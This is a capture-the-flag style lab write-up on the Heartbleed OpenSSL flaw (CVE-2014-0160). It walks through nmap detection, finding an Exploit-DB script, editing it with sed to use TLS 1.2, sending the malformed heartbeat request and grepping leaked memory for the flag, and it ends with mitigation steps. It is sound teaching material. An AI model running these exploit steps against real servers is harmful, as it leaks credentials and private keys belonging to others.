# Heartbleed Vulnerability Analysis — CVE-2014-0160

> A practical vulnerability analysis and exploitation walkthrough using TryHackMe's Heartbleed lab.

## Table of Contents

1. [Introduction](#1-introduction)
2. [What Is Heartbleed?](#2-what-is-heartbleed)
3. [Understanding TLS Heartbeat](#3-understanding-tls-heartbeat)
4. [How the Vulnerability Works](#4-how-the-vulnerability-works)
5. [Lab Environment](#5-lab-environment)
6. [Step 1 — Reconnaissance with Nmap](#6-step-1--reconnaissance-with-nmap)
7. [Step 2 — Detecting Heartbleed](#7-step-2--detecting-heartbleed)
8. [Step 3 — Finding an Exploit](#8-step-3--finding-an-exploit)
9. [Step 4 — Understanding the Exploit Script](#9-step-4--understanding-the-exploit-script)
10. [Step 5 — Troubleshooting TLS Compatibility](#10-step-5--troubleshooting-tls-compatibility)
11. [Step 6 — Exploiting the Vulnerability](#11-step-6--exploiting-the-vulnerability)
12. [Step 7 — Analyzing the Memory Dump](#12-step-7--analyzing-the-memory-dump)
13. [Impact and Mitigation](#13-impact-and-mitigation)
14. [Key Takeaways](#14-key-takeaways)
15. [References](#15-references)

---

## 1. Introduction

Heartbleed is a critical security vulnerability discovered in OpenSSL in 2014.

It allowed an attacker to read sensitive information from a vulnerable server's memory by sending specially crafted TLS Heartbeat requests.

The vulnerability is identified as:

| Attribute | Details |
|---|---|
| Name | Heartbleed |
| CVE | CVE-2014-0160 |
| Affected software | Vulnerable OpenSSL versions |
| Affected versions | OpenSSL 1.0.1 through 1.0.1f |
| Vulnerability type | Out-of-Bounds Read |
| Primary impact | Information Disclosure |
| Severity | Critical |

**What did we achieve in this lab?**

- Discovered the target's running services.
- Identified a vulnerable TLS service.
- Located a publicly available exploit.
- Investigated and modified an old Python exploit script.
- Successfully triggered the vulnerability.
- Recovered the TryHackMe flag from leaked memory.

## 2. What Is Heartbleed?

Before understanding Heartbleed, we need to understand SSL, TLS, and OpenSSL.

### SSL and TLS

SSL (Secure Sockets Layer) and TLS (Transport Layer Security) are cryptographic protocols used to protect communication between systems.

TLS is the modern successor to SSL.

For example, when a browser connects to an HTTPS website, TLS helps protect the communication.

TLS provides:

| Security property | Meaning |
|---|---|
| Confidentiality | Protects data from being read by unauthorized parties |
| Integrity | Helps detect unauthorized changes to data |
| Authentication | Helps verify the identity of the communicating server |

### What is OpenSSL?

OpenSSL is a widely used software library that implements cryptographic functionality and protocols, including TLS.

Heartbleed was not a failure of encryption itself.

It was a programming error in OpenSSL's implementation of the TLS Heartbeat extension.

This distinction is important:

**TLS was not fundamentally broken. A vulnerable OpenSSL implementation handled Heartbeat requests incorrectly.**

## 3. Understanding TLS Heartbeat

The TLS Heartbeat extension allows two communicating systems to check whether a connection is still alive.

Imagine a client wants to check whether a server is still responding.

It sends a Heartbeat request, and the server returns the supplied payload.

### Normal Heartbeat communication

```text
       CLIENT                         SERVER
          |                              |
          |------ Heartbeat Request ---->|
          |                              |
          |       Checks request         |
          |                              |
          |<----- Heartbeat Response ----|
          |                              |
          |       Connection alive       |
```

### Heartbeat request structure

A Heartbeat message contains:

| Field | Purpose |
|---|---|
| Message Type | Identifies whether it is a request or response |
| Payload Length | Declares the size of the payload |
| Payload | Actual data being sent |
| Padding | Additional bytes required by the protocol |

The important point is that the declared payload length must match the actual payload length.

The server must validate this information before processing the request.

## 4. How the Vulnerability Works

The Heartbleed vulnerability occurred because vulnerable OpenSSL versions did not properly validate the declared payload length against the actual payload.

An attacker could send a request that declared a very large payload while providing little or no actual payload data.

The vulnerable server could then read beyond the supplied payload and disclose additional data from its process memory.

### Normal behavior

```text
Client sends:
Declared length: 5 bytes
Actual payload:  5 bytes

Server:
Validates the length
Returns the expected payload
```

### Vulnerable behavior

```text
Attacker sends:
Declared length: 16,384 bytes
Actual payload:  0 bytes

             |
             v

Vulnerable server does not
properly validate the length

             |
             v

Server reads beyond the
actual supplied payload

             |
             v

Additional process memory
may be returned to attacker
```

### What information could be leaked?

The server's memory could contain:

- Usernames and passwords
- Session tokens
- Authentication information
- Private cryptographic keys
- Other sensitive application data

The leaked information depends on what happens to be present in the process memory at the time of the request.

**Important:** Heartbleed was an information disclosure vulnerability. It did not automatically give an attacker administrator access or execute commands on the server.

### Root Cause

| Item | Explanation |
|---|---|
| Root cause | Improper payload length validation |
| Technical weakness | Out-of-Bounds Read |
| Result | Unauthorized memory disclosure |
| Security impact | Confidentiality compromise |

## 5. Lab Environment

This analysis was performed in an authorized TryHackMe lab.

| Component | Details |
|---|---|
| Platform | TryHackMe |
| Target machine | TryHackMe lab machine |
| Attacker machine | TryHackMe AttackBox |
| Target IP | `10.113.117.40` |
| Main service | HTTPS |
| Target port | TCP 443 |
| Exploitation language | Python 2 |
| Main tools | Nmap, SearchSploit, Python |

> Note: The target IP above was specific to this lab session. Lab machine IP addresses may change.

## 6. Step 1 — Reconnaissance with Nmap

The first step was to discover which services were running on the target machine.

### Command

```bash
nmap -sV -sC -p- 10.113.117.40
```

### Understanding the options

| Option | Purpose |
|---|---|
| `-sV` | Detects service versions |
| `-sC` | Runs Nmap's default scripts |
| `-p-` | Scans all TCP ports |
| Target IP | Specifies the machine to scan |

### Important scan results

```text
PORT       STATE SERVICE  VERSION
22/tcp     open  ssh      OpenSSH 7.4
111/tcp    open  rpcbind  2-4
443/tcp    open  ssl/http nginx 1.15.7
50741/tcp  open  status   1 (RPC #100024)
```

### Interpreting the results

| Port | Service | Observation |
|---|---|---|
| 22 | SSH | Remote administration service |
| 111 | RPC | Remote procedure call service |
| 443 | HTTPS | Encrypted web communication |
| 50741 | RPC status | RPC-related service |

Our primary interest was port **443**, because Heartbleed affects vulnerable TLS implementations.

The scan also displayed an nginx version and TLS certificate information.

However:

- An nginx version does not confirm the OpenSSL version.
- An expired TLS certificate does not prove Heartbleed vulnerability.
- A dedicated vulnerability check is required.

## 7. Step 2 — Detecting Heartbleed

Nmap provides a dedicated NSE script for detecting Heartbleed.

### Command

```bash
nmap -p 443 --script ssl-heartbleed 10.113.117.40
```

### Understanding the command

| Part | Purpose |
|---|---|
| `-p 443` | Scans only TCP port 443 |
| `--script ssl-heartbleed` | Runs the Heartbleed detection script |
| Target IP | Specifies the target machine |

### Result

```text
443/tcp open  https

| ssl-heartbleed:
|   VULNERABLE:
|   The Heartbleed Bug is a serious vulnerability
|   in the OpenSSL library.
|
|   State: VULNERABLE
|   Risk factor: High
```

The target was reported as vulnerable to Heartbleed.

### What is NSE?

NSE stands for Nmap Scripting Engine.

It extends Nmap's capabilities by allowing scripts to perform additional checks.

Examples include:

- Service enumeration
- Vulnerability detection
- Network discovery
- Service-specific information gathering

**Key learning:** Nmap is not only a port scanner. Its scripting engine can also help identify security weaknesses.

## 8. Step 3 — Finding an Exploit

After detecting the vulnerability, we searched for publicly available exploit code.

We used SearchSploit.

### Command

```bash
searchsploit heartbleed
```

SearchSploit searches the local Exploit Database collection for matching exploit information.

One of the results was:

```text
multiple/remote/32764.py
```

This was an older Python exploit for Heartbleed.

### Finding the exploit's local path

```bash
searchsploit -p 32764
```

Example result:

```text
/opt/exploitdb/exploits/multiple/remote/32764.py
```

### What does `-p` do?

The `-p` option displays the local path of the selected exploit.

### Important distinction

SearchSploit does not automatically exploit the target.

It helps us locate publicly available exploit code that we can investigate and use in an authorized environment.

## 9. Step 4 — Understanding the Exploit Script

The exploit we found was written for Python 2.

We checked the available Python versions:

```bash
python2 --version
python3 --version
```

The AttackBox had Python 2 installed, so we could run the original script with Python 2.

### Important functions in the script

| Function | Purpose |
|---|---|
| `h2bin()` | Converts hexadecimal text into binary data |
| `create_hello()` | Constructs a TLS Client Hello message |
| `create_hb()` | Constructs the Heartbeat request |
| `recvmsg()` | Receives TLS records from the server |
| `hit_hb()` | Processes and examines the Heartbeat response |
| `main()` | Controls the overall connection and testing process |

### Understanding the Heartbeat request

The script contained this function:

```python
def create_hb(version):
    hb = h2bin('18 ' + version + ' 00 03 01 40 00')
    return hb
```

This hexadecimal sequence is important.

For the TLS 1.2 attempt, the request becomes:

```text
18 03 03 00 03 01 40 00
```

Let's break it down:

| Hexadecimal | Meaning |
|---|---|
| `18` | TLS Heartbeat record type |
| `03 03` | TLS 1.2 record version |
| `00 03` | TLS record payload length: 3 bytes |
| `01` | Heartbeat Request message type |
| `40 00` | Declared Heartbeat payload length: 16,384 bytes |

Notice the important mismatch:

The Heartbeat message declares a payload length of 16,384 bytes, but the request does not provide an actual payload of that size.

This is the condition the exploit uses to test the vulnerable implementation.

## 10. Step 5 — Troubleshooting TLS Compatibility

We initially tried running the original exploit:

```bash
python2 /opt/exploitdb/exploits/multiple/remote/32764.py 10.113.117.40
```

However, the initial attempt failed.

The script tried multiple SSL/TLS versions, beginning with SSL 3.0.

The target rejected the initial protocol attempt.

This did not prove that the target was safe or patched.

### Creating a separate copy

Instead of changing the original Exploit-DB file, we created a working copy:

```bash
cp /opt/exploitdb/exploits/multiple/remote/32764.py /tmp/hb.py
```

This created a copy named `hb.py`.

### Modifying the TLS version list

We then used:

```bash
sed -i "/version.append/d; /version = \[\]/a version.append(['TLS 1.2','03 03'])" /tmp/hb.py
```

This modification removed the existing version entries and added a TLS 1.2 entry.

### Understanding the `sed` options

| Part | Meaning |
|---|---|
| `sed` | Stream editor used to modify text |
| `-i` | Modifies the file directly |
| `/version.append/d` | Deletes matching version entries |
| `/version = \[\]/a` | Adds a new line after the matching list initialization |
| `version.append(...)` | Adds TLS 1.2 to the version list |

The goal was to make the script test TLS 1.2 rather than continuing through the original protocol list.

## 11. Step 6 — Exploiting the Vulnerability

After modifying the script, we executed:

```bash
python2 /tmp/hb.py 10.113.117.40
```

The exploit successfully communicated with the target.

### Important output

```text
WARNING: server returned more data than it should - server is vulnerable!
```

This was the key result.

It indicated that the server returned more data than the expected Heartbeat response.

That additional data came from the server process memory.

### What happened?

```text
       ATTACKER
           |
           | TLS connection
           v
      VULNERABLE SERVER
           |
           | Malformed Heartbeat request
           v
    Improper length validation
           |
           v
    Out-of-Bounds memory read
           |
           v
    Extra memory data returned
           |
           v
       ATTACKER
```

The vulnerability was successfully triggered in the lab.

## 12. Step 7 — Analyzing the Memory Dump

We wanted to save the exploit output so that we could inspect it more carefully.

### Saving the output

```bash
python2 /tmp/hb.py 10.113.117.40 2>&1 | tee /tmp/heartbleed.txt
```

### Understanding the command

| Part | Purpose |
|---|---|
| `python2` | Runs the exploit using Python 2 |
| `/tmp/hb.py` | Exploit script |
| Target IP | Target machine |
| `2>&1` | Redirects standard error into standard output |
| `|` | Sends the combined output to the next command |
| `tee` | Displays output and saves a copy |
| `/tmp/heartbleed.txt` | Output file |

### Searching the output

We used:

```bash
grep -nE 'WARNING|received heartbeat|THM|received message' /tmp/heartbleed.txt
```

### Understanding the grep options

| Option | Purpose |
|---|---|
| `grep` | Searches text for matching patterns |
| `-n` | Displays matching line numbers |
| `-E` | Enables extended regular expressions |
| `|` inside the pattern | Matches any of the listed alternatives |

The command searched for useful indicators, including Heartbeat responses and the TryHackMe flag prefix.

### Inspecting the relevant memory dump

We found this content:

```text
0150: ...  sage=THM{sSl-Is-
0160: 42 61 44 7D ...
```

The flag was split across two lines in the hexadecimal dump.

Combining the readable ASCII content gave:

```text
THM{sSl-Is-BaD}
```

### Why was the flag split?

The exploit displayed memory in a hexadecimal dump format.

The ASCII representation of the leaked bytes was divided into separate rows.

The flag was present in the memory dump, but its text crossed a row boundary.

We inspected the surrounding lines and reconstructed the complete value.

**Lab flag:**

```text
THM{sSl-Is-BaD}
```

The flag confirmed successful completion of the TryHackMe challenge.

## 13. Impact and Mitigation

### Security Impact

Heartbleed was particularly dangerous because it could expose sensitive information without requiring normal authentication.

| Potentially exposed information | Possible consequence |
|---|---|
| User credentials | Account compromise |
| Session tokens | Session hijacking |
| Private keys | Potential compromise of protected communications |
| Application memory | Exposure of sensitive information |

The actual impact depended on the data present in the affected process memory.

### Mitigation

The primary fix was to use a patched OpenSSL version.

Organizations affected by Heartbleed should also consider:

1. Updating vulnerable OpenSSL installations.
2. Restarting affected services so patched libraries are loaded.
3. Replacing potentially exposed private keys and certificates.
4. Revoking and reissuing certificates where necessary.
5. Resetting potentially exposed credentials.
6. Reviewing session tokens and authentication systems.

**Important:** Simply renewing an SSL/TLS certificate does not fix Heartbleed. The vulnerable OpenSSL implementation must be patched.

## 14. Key Takeaways

This lab provided practical experience with vulnerability discovery, exploit research, and memory disclosure.

| Area | What I learned |
|---|---|
| Reconnaissance | Identifying running services with Nmap |
| Nmap NSE | Using scripts for vulnerability detection |
| CVE research | Identifying vulnerabilities through CVE references |
| SearchSploit | Locating publicly available exploit code |
| Python | Understanding an existing exploit script |
| TLS | Understanding the Heartbeat mechanism |
| Exploitation | Triggering a memory disclosure vulnerability |
| Linux commands | Using `cp`, `sed`, `grep`, and `tee` |
| Memory analysis | Identifying useful information in leaked memory |

### My Understanding of Heartbleed

Heartbleed happens when a vulnerable server does not properly validate the payload length in a TLS Heartbeat request.

An attacker can declare a payload length larger than the actual supplied payload.

If the server processes the request incorrectly, it may read beyond the intended payload boundary and return additional information from its process memory.

This is an example of an **Out-of-Bounds Read** vulnerability.

### Final Lab Workflow

```text
Reconnaissance
     |
     v
Nmap Service Detection
     |
     v
Heartbleed Detection
     |
     v
SearchSploit
     |
     v
Exploit Analysis
     |
     v
TLS Compatibility Troubleshooting
     |
     v
Exploit Execution
     |
     v
Memory Dump Analysis
     |
     v
Flag Recovery
```

---

## 15. References

- [CVE-2014-0160 — NIST National Vulnerability Database](https://nvd.nist.gov/vuln/detail/CVE-2014-0160)
- [OpenSSL Security Advisory — Heartbleed](https://www.openssl.org/news/secadv/20140407.txt)
- [Nmap NSE Documentation](https://nmap.org/book/nse.html)
- [Exploit Database](https://www.exploit-db.com/)
- [SearchSploit Documentation](https://www.exploit-db.com/searchsploit)
- [TryHackMe — Heartbleed](https://tryhackme.com/room/heartbleed)

---

**Lab Status:** Successfully completed  
**Vulnerability:** CVE-2014-0160  
**Primary Weakness:** Out-of-Bounds Read  
**Practical Result:** Sensitive process memory disclosure demonstrated in an authorized lab.
